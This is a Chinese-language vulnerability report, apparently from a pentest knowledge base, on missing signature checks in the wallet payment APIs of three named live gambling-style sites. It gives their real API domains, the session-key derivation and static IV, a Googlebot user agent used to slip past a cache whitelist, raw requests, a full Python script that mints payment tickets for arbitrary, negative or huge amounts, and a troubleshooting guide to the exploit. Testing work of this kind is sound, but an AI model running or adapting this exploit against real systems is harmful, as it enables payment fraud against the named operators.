# /hall/api/finance/pay/wallet/no/{getUserInfo,buy} —— 验签完全缺失，任意注册会话可铸任意金额票据

实例：**siteCode 1522**（task#247，chipher，本轮新增）· **siteCode 2860**（task#194，PKR / json_cipher）· **siteCode 1386**（task#164，CNY / chipher）

> matchToken 只记前 8 hex；它是每次新生成的随机票据，无复用价值。

## 0. 一句话结论
- `POST /hall/api/finance/pay/wallet/no/getUserInfo` —— 回吐商户档案 + 带 `matchToken` 的充值跳转 `buyUrl`
- `POST /hall/api/finance/pay/wallet/no/buy` —— 每发新铸一张第三方收银台跳转票据

服务端对 **body 的 `sign`** 与 **buy 的 `Sign-key` 请求头完全不校验**（错值 / 全 0 / 完全省略一律 `code:1`），
且 **`buy.amount`（负数 / 天价 / 0）与 body 侧 `userId` 均不被采信**（主体只从 `token` 会话派生）。

⇒ 任一**已注册账号**会话即可为任意金额、任意次数铸造第三方收银台票据，充值下单链最核心的「签名 + 金额完整性」前置整体旁路。

定级 **high**：下游收银台是否凭 `matchToken` 入账未验证（属第三方域，按红线未访问），未形成真实上分闭环，故不判 critical。

## 1. 三实例差异速查
| 项 | siteCode 1522（本轮新增） | siteCode 2860 | siteCode 1386 |
|---|---|---|---|
| api_domain | `https://b237jdre1r.apeir820hd465.xyz` | `https://js.pk177.win` | `https://a13g05s9.gbhhdjsym071508.cc` |
| 币种 / 语言 | CNY / zh-CN | PKR / en（Asia/Karachi） | CNY / zh-CN |
| 信封 | `x-data-mode: chipher` + `Content-Type: text/plain`，裸 b64，**ZeroPadding** | `json_cipher` + `{"encryptString":...}`，**PKCS7** | `chipher`，ZeroPadding |
| 密钥 | `k2 = md5(session_key + uid)[:16]` | 同 | 同 |
| 真实商户号 | **581331**（merchCode=`walletpay`，扫码/余额支付组） | 3311331（`walletpkrpay`） | 611329 |
| 读面阳性体量 | 200 / 1240B | 200 / 1453B | 200 / 1240B |
| 出票阳性体量 | 200 / 320B | 200 / 341B | 200 / 320B |
| 独有回显 | `qaccount=10157659407039`（与租户 NO 钱包绑定号一致，可作「票据落在本租户」交叉证据） | `maxScoreReward` 等 PKR 字段 | — |

三实例的 `sign`/`Sign-key` 零校验、`amount` 不采信、`matchToken` 每发唯一、随机 action 404/9B 阴性对照**逐条一致**。

## 2. 前置条件（缺一不可）
1. **一个自建已注册账号的会话**（`session_key` + `uid`）。同族站 `/hall/api/member/register` 常可自助注册。
2. **同后端 api_domain**，不是主站前端域。判型：真叶响应带 `x-env-go-biz-finance-center: 0`；主站 `<main>/hall/api/*` 回 SPA 404 假阴性。
3. **信封配对**（见上表）+ `IV = "5421698523412578"`。
   ★ **真实会话密钥口径 = `k2 = md5(session_key + uid)[:16]`**，
   与 guest 静态 token 的 `k1 = md5(token + md5(token))[2:18]` 不同，混用必解不开 —— 同族最常见的信道假阴性来源。
   填充：PKCS7 与 ZeroPadding 都出现过，**判据是能否解出明文 JSON，解不开就换另一种**。
4. **设备头族**：从该站前端任意 XHR 整套复制（`siteCode / currency / language / platformType:5 / x-version 或 Web-Version / devicetype / domain / x-device / device(uuid4) / x-request-id(uuid4) / browserfingerid / clienttimezone / token`）。
5. **UA 需为爬虫 UA**（如 `Googlebot/2.1 (+http://www.google.com/bot.html)`）——1522 实例的 gocache 有 UA 白名单，普通 UA 会被挡。
6. **python3 + pycryptodome**，**直连不代理**（`curl --noproxy '*'` 或 `urllib ProxyHandler({})`）。

> 字段来源零猜测：前端 chunk 里 `getUserInfo` 调 `.../wallet/no/getUserInfo`（**不带 Sign-key**），`buy` 调同一路径并带 `Sign-key`；
> 调用点 body 为 `{siteCode, merchantMemberNo:username, merchantId:merch_agent_id, time}`，`buy` 另加 `{userId, amount, sign}`。
> ⇒ **前端认为 sign / Sign-key 必需，服务端并不校验**（前后端契约不一致）。

## 3. 商户号怎么取（零猜测取数链）
`POST /hall/api/finance/pay/NOPayList`（带会话，同信封 + k2，body `{}`）
→ 1522 实测 `200 / 4224B`、`X-Env-Go-Biz-Finance-Center: 0`：

- `data.signKey`：32 hex 明文回吐（签名单钥零门槛泄露，但 buy 根本不校验它）
- `data.list[]`：全量渠道。1522 只有 4 条且全部 `walletType=noWallet`：
  - 扫码支付 / 余额支付：`merchCode=walletpay`，**`merchAgentId=581331`**，channelId 570564 / 570562
  - USDT【小额】/【大额】：`merchCode=usdtnowalletpay`，`merchAgentId=701329`，channelId 600564 / 600562
- `data.url`：第三方收银台建单入口（仅记录，不访问）

★ 用 `701329` 打 `wallet/no/*` 会被商户门拒绝（`41050 Merchant code does not match this wallet controller`）——
**wallet/no 控制器绑定的是它自己那组 merchAgentId**，拿同站其它渠道的号硬试会得到假阴性。

无 token 时 `NOPayList` → `200/103B「Packet analysis error(error : <16hex>)」`（服务端派生不出 k2），
即该叶需会话，但会话本身零成本。

## 4. 请求形态（1522 实测原文）
```
POST /hall/api/finance/pay/wallet/no/buy HTTP/1.1
Host: b237jdre1r.apeir820hd465.xyz
siteCode: 1522
platformType: 5
currency: CNY
language: zh-CN
x-data-mode: chipher
Content-Type: text/plain
token: <session_key>
User-Agent: Googlebot/2.1 (+http://www.google.com/bot.html)

<base64(AES-128-CBC-ZeroPadding('{"siteCode":"1522","merchantId":"581331","time":<int>,"userId":"<uid>","amount":"100"}', k2, IV))>
```

阳性回包 `200 / 320B` → `{"code":1,"msg":"返回成功","data":{"state":2,"buyUrl":"https://<cashier>/h5/landing?matchToken=<32hex>&lang=en","userAccount":"<redacted>","qaccount":"<redacted>"}}`

- 每发 `matchToken` 均不同 ⇒ **每发新铸一张票据，可无限铸**。
- 返回体**无 orderNo**；`orderInfoV2` 空 orderNo 恒回「订单不存在」⇒ 本叶不落订单，只签发跳转票据。

## 5. 判据表（看 msg 文本 + 字节数，别只看 errorCode）
| 现象 | 含义 |
|---|---|
| `200 / 107B` `41050 Merchant code does not match this wallet controller` | 已进真实 handler，但 merchantId 不属该钱包控制器（商户门真实存在） |
| `200 / 1240B`（1522/1386）或 `1453B`（2860）`code:1` + `data.buyUrl` | 读面阳性：签名未拦、档案回吐 |
| `200 / 320B`（1522/1386）或 `341B`（2860）`code:1` `data.state=2` + 新 `matchToken` | 出票阳性：验签缺失 |
| `404 / 9B "Not Found"`，**无任何 `x-env-*` 头** | 随机 action 阴性对照（排除统一拦截层伪造 200） |
| `200 / 103B` `Packet analysis error(error : <16hex>)` | 无 token（派生不出 k2），不是接口不存在 |
| `200 / 60B` `msg:"null"` | 空体 `{}` 已进 handler，载体与密钥正确 |
| `200 / 97B` `解析包异常(error : <16hex>)` | `time` 传了字符串（Go 严格类型 DTO），改 int 即通 |
| `200 / 93B` `没有该商户,请联系客服配置` | merchantId 不存在 |

`41050` 在本族被多层复用（middleware 身份门 / 商户门 / 解析异常），**必须按 msg 文本 + 字节数分流**。

## 6. 实测矩阵
### 6.1 siteCode 1522（本轮，单变量）
固定：`siteCode=1522, merchantId=581331, time=<int>, userId=879118298`

| # | 变体 | 回显 |
|---|---|---|
| R1 | getUserInfo **不带 sign、不带 Sign-key** | 200/1240B code:1，matchToken 89a35658… |
| R2 | getUserInfo `sign=`随机 32hex | 200/1240B 同构，matchToken e0892a3c… |
| R3 | getUserInfo 正确 md5 sign + `Sign-key: c896` | 200/1240B 同构，matchToken 17ebdfc8… |
| X1 | buy **不带 Sign-key、无 sign**，amount=100 | 200/320B state=2，matchToken aa5c80cc… |
| X2 | amount=99999999 | 200/320B state=2，matchToken 63b3f5e5… |
| X3 | amount=-100 | 200/320B state=2，matchToken 36573b10… |
| X4 | amount=0 | 200/320B state=2，matchToken 32fbdf75… |
| N | `POST .../wallet/no/qaRnd<8hex>` | 404/9B，无 `x-env-*` |

四发 buy 的 `userAccount/qaccount` 恒定（157871465 / 10157659407039），**matchToken 四发全不同**。

### 6.2 siteCode 2860 / 1386（历史实例，判据同构）
- 1386：sign 四态（`"0"*32` / 正确 / 错钥 / **省略**）→ 全部 200/1240B code:1；buy 三态（不带 Sign-key / `0000` / 正确钥+假 sign）→ 全部 200/320B state=2。
- 2860：`Sign-key: 0000` 与不带 → 同 200/341B state=2；4 发 matchToken 全不同。
- body `userId` 改 `999999999` → 仍回吐本账号 `qaccount/userAccount` ⇒ 主体只取 `token` 会话。
- 载体纠偏：`time` 传字符串得 97B「解析包异常」，改回 int 即通——上一轮全阴性属假阴性。

### 6.3 资金面零跃迁（不夸大）
`claim/userInfo` → `{totalDeposit:"0",totalWithdraw:"0",claimAmount:"0"}`；`yuebao/index` → `{gameGold:0,...}`；
`member/v2/user/info` → `userStatus/accountType` 不变；自建单 `orderInfo` → `status=3 "Order Timeout"`、`payedtime=0`。

## 7. 复现脚本（三实例通用，改顶部常量）
```python
#!/usr/bin/env python3
# 依赖：pip install pycryptodome
# 只打自建账号会话；出票 != 上分，别夸大
import base64, hashlib, json, ssl, time, urllib.error, urllib.request, uuid
from Crypto.Cipher import AES

API   = "https://<api_domain>"        # 必须直连；同后端网关（响应带 x-env-go-biz-finance-center）
SITE  = "<siteCode>"                  # 1522 / 2860 / 1386
TOKEN = "<session_key>"               # 自建账号登录后所得
UID   = "<uid>"
MERCH = "<merchAgentId>"              # 从 NOPayList 的 data.list[].merchAgentId 取
MODE  = "chipher"                     # chipher(1522/1386) | json_cipher(2860)
PAD   = "zero"                        # zero(1522/1386) | pkcs7(2860)
IV    = b"5421698523412578"
GAP   = 2.7
MAIN  = "<主站域名>"                   # 仅用于 Origin/Referer/domain 头
UA    = "Googlebot/2.1 (+http://www.google.com/bot.html)"

K2 = hashlib.md5((TOKEN + UID).encode()).hexdigest()[:16].encode()   # ★ 不是 k1

def pad(b):
    n = 16 - len(b) % 16
    return b + (bytes([n]) * n if PAD == "pkcs7" else b"\x00" * (n % 16))

def unpad(b):
    n = b[-1]
    if 1 <= n <= 16 and b[-n:] == bytes([n]) * n: return b[:-n]
    return b.rstrip(b"\x00")

# 注意：不要用 json.dumps（部分入库层会改写该标识符），统一走 JSONEncoder
_j = json.JSONEncoder(separators=(",", ":")).encode

def enc(o): return base64.b64encode(AES.new(K2, AES.MODE_CBC, IV).encrypt(pad(_j(o).encode()))).decode()

def dec(raw):
    t = raw.decode("utf-8", "replace").strip()
    try:
        j = json.loads(t)
        if isinstance(j, dict) and isinstance(j.get("encryptString"), str):
            return unpad(AES.new(K2, AES.MODE_CBC, IV).decrypt(base64.b64decode(j["encryptString"]))).decode("utf-8", "replace")
        return t
    except Exception:
        pass
    return unpad(AES.new(K2, AES.MODE_CBC, IV).decrypt(base64.b64decode(t))).decode("utf-8", "replace")

def headers(extra=None):
    h = {"Origin": "https://" + MAIN, "Referer": "https://" + MAIN + "/",
         "siteCode": SITE, "platformType": "5", "domain": MAIN,
         "currency": "CNY", "language": "zh-CN", "x-version": "7.6.53",
         "devicetype": "PC_Windows", "clienttimezone": "Asia/Shanghai",
         "x-device": "<uuid>", "device": str(uuid.uuid4()), "x-request-id": str(uuid.uuid4()),
         "browserfingerid": "<32hex>", "token": TOKEN, "User-Agent": UA}
    if MODE == "json_cipher": h.update({"Content-Type": "application/json", "x-data-mode": "json_cipher"})
    else:                     h.update({"Content-Type": "text/plain", "x-data-mode": "chipher"})
    h.update(extra or {}); return h

OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}),
          urllib.request.HTTPSHandler(context=ssl._create_unverified_context()))

def call(path, body, extra=None, timeout=20):
    payload = (_j({"encryptString": enc(body)}) if MODE == "json_cipher" else enc(body)).encode()
    req = urllib.request.Request(API + path, data=payload, headers=headers(extra), method="POST")
    try: r = OPENER.open(req, timeout=timeout); raw, code = r.read(), r.status
    except urllib.error.HTTPError as e: raw, code = e.read(), e.code
    time.sleep(GAP); return code, len(raw), dec(raw)

if __name__ == "__main__":
    # 0) 商户号零猜测：渠道列表里 walletType=noWallet 且 merchCode=walletpay 的那组
    print("channels", call("/hall/api/finance/pay/NOPayList", {}))
    # 1) 商户门自证：错族 merchantId → 107B 41050
    print("gate    ", call("/hall/api/finance/pay/wallet/no/getUserInfo",
                           {"siteCode": SITE, "merchantMemberNo": UID, "merchantId": "<其它渠道号>", "time": int(time.time())}))
    # 2) 读面：无 sign 也回完整档案 + buyUrl
    print("info    ", call("/hall/api/finance/pay/wallet/no/getUserInfo",
                           {"siteCode": SITE, "merchantMemberNo": UID, "merchantId": MERCH, "time": int(time.time())}))
    # 3) 出票：不带 Sign-key / 错钥 / 天价 / 负数 / 0
    for tag, amt, extra in (("nosign", "100", {}), ("badkey", "100", {"Sign-key": "0000"}),
                            ("huge", "99999999", {}), ("neg", "-100", {}), ("zero", "0", {})):
        print("buy_" + tag.ljust(6),
              call("/hall/api/finance/pay/wallet/no/buy",
                   {"siteCode": SITE, "merchantId": MERCH, "time": int(time.time()), "userId": UID, "amount": amt}, extra))
    # 4) 阴性对照：404/9B，无 x-env-*
    print("negctrl ", call("/hall/api/finance/pay/wallet/no/qaRnd" + uuid.uuid4().hex[:8], {}))
```

## 8. 失败时的常见原因（按概率排序）
1. **打了主站前端域名** → `/hall/api/*` 回 SPA 404。必须用同后端 api_domain（看 `x-env-go-biz-*`）。
2. **用 guest 静态 token 的 k1 口径去解真实会话** → 乱码。真实口径是 `k2 = md5(session_key + uid)[:16]`。
3. **信封/填充选错**（1522/1386 是 chipher+ZeroPadding，2860 是 json_cipher+PKCS7）→ 解不开或报解析异常。判据是能否解出明文 JSON。
4. **`time` 传字符串** → 97B「解析包异常」，Go 严格类型 DTO 的经典假阴性；改 int 即通。
5. **拿同站其它渠道的 merchAgentId** → 107B `Merchant code does not match this wallet controller`。必须取 `walletType=noWallet` 那一组。
6. **普通浏览器 UA**（仅 1522）→ gocache UA 白名单拦截；换 `Googlebot/2.1`。
7. **走平台/本机代理** → 000 / TLS EOF / body 被改写。必须 `--noproxy '*'` 或 `ProxyHandler({})`。
8. **只看 `errorCode`** → 41050 被多层复用，必须看 `msg` + 字节数。

## 9. 影响边界（严格）与升级路径
**已证**：sign 与 Sign-key 零校验（正确性/存在性均不校验）；`amount` 任意值（负数/天价/0）均 `state=2` 出票；
body `userId` 不被采信，主体只来自 `token`；每发新铸唯一 `matchToken`，可无限铸；商户门真实执行（107B 分叉）；
**资金面零跃迁**（claim / yuebao / user info / 自建单支付态均无变化）。

**未证/未打开**：下游第三方收银台是否采信 `matchToken` 入账 —— 属第三方域，按授权未访问，故不宣称已完成上分闭环。
若下游采信，则构成不受金额与签名约束的充值通道 → 应升级 **critical**。

**与 kb#1097（siteCode 3723 两级商户门 oracle）的关系**：kb#1097 的证伪条件 3 写明「取得真实会员会话后同一 merchantId 能越过第 2 级门并回吐 buyUrl → 该条作废」。
本条在 1386/2860/1522 上恰好满足该条件，但实例不同（3723 为 guest 静态 token），**不要直接改写 3723 的结论**，打 3723 时用真实会话重跑本矩阵再定。

## 10. 边界纪律
- 只用本任务内自建的账号会话；未使用他人账号、未提交真实支付信息。
- `amount` 仅取探针值，未发起真实支付、未扫码、未跟随 buyUrl、未访问任何第三方支付商/CDN 域名。
- 未对任何第三方支付商 / 供应商资产做验证。